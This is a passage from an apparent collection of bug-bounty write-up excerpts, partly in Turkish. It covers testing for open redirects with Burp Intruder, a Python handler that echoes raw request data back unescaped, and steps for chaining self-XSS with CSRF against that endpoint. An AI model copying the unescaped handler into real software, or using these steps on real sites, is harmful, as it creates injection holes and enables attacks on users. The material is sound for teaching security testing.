3xx olan URL'ler önümde sıralanıyor ve intruder'a gönderiyorum. 
Payloadlarımı yerleştiriyorum, encoding'i kapatıyorum ve follow redirections ayarını always yapıyorum. 
Response'ları incelediğimde redirect işlemi başarılı olmuş ise open redirection zaafiyeti var tanısını koyuyorum
```

## 337. Unveiling the Secrets
- Source: `telegram writeups (verbatim excerpts)`

```
def exam_task_handler(): 
    payload = request.get_data(as_text=True) or '(empty payload)'  
    print('Received task with payload: {}'.format(payload))  
    return'Printed task payload: {}'.format(payload)
```

## 338. Unveiling the Secrets
- Source: `telegram writeups (verbatim excerpts)`

```
1. Visit the service
2. Navigate to the /example_task_handler endpoint
3. You will receive a "Method not allowed" error 
   because only HTTP POST requests are allowed.
4. Intercept the request and change the method type from GET to POST.
    
5. Trigger the XSS payload 
   which will allow you to execute malicious code on your own system 
   (Self-XSS)
    
6. Chain the Self-XSS vulnerability with a CSRF attack 
   (meaningful impact)
```
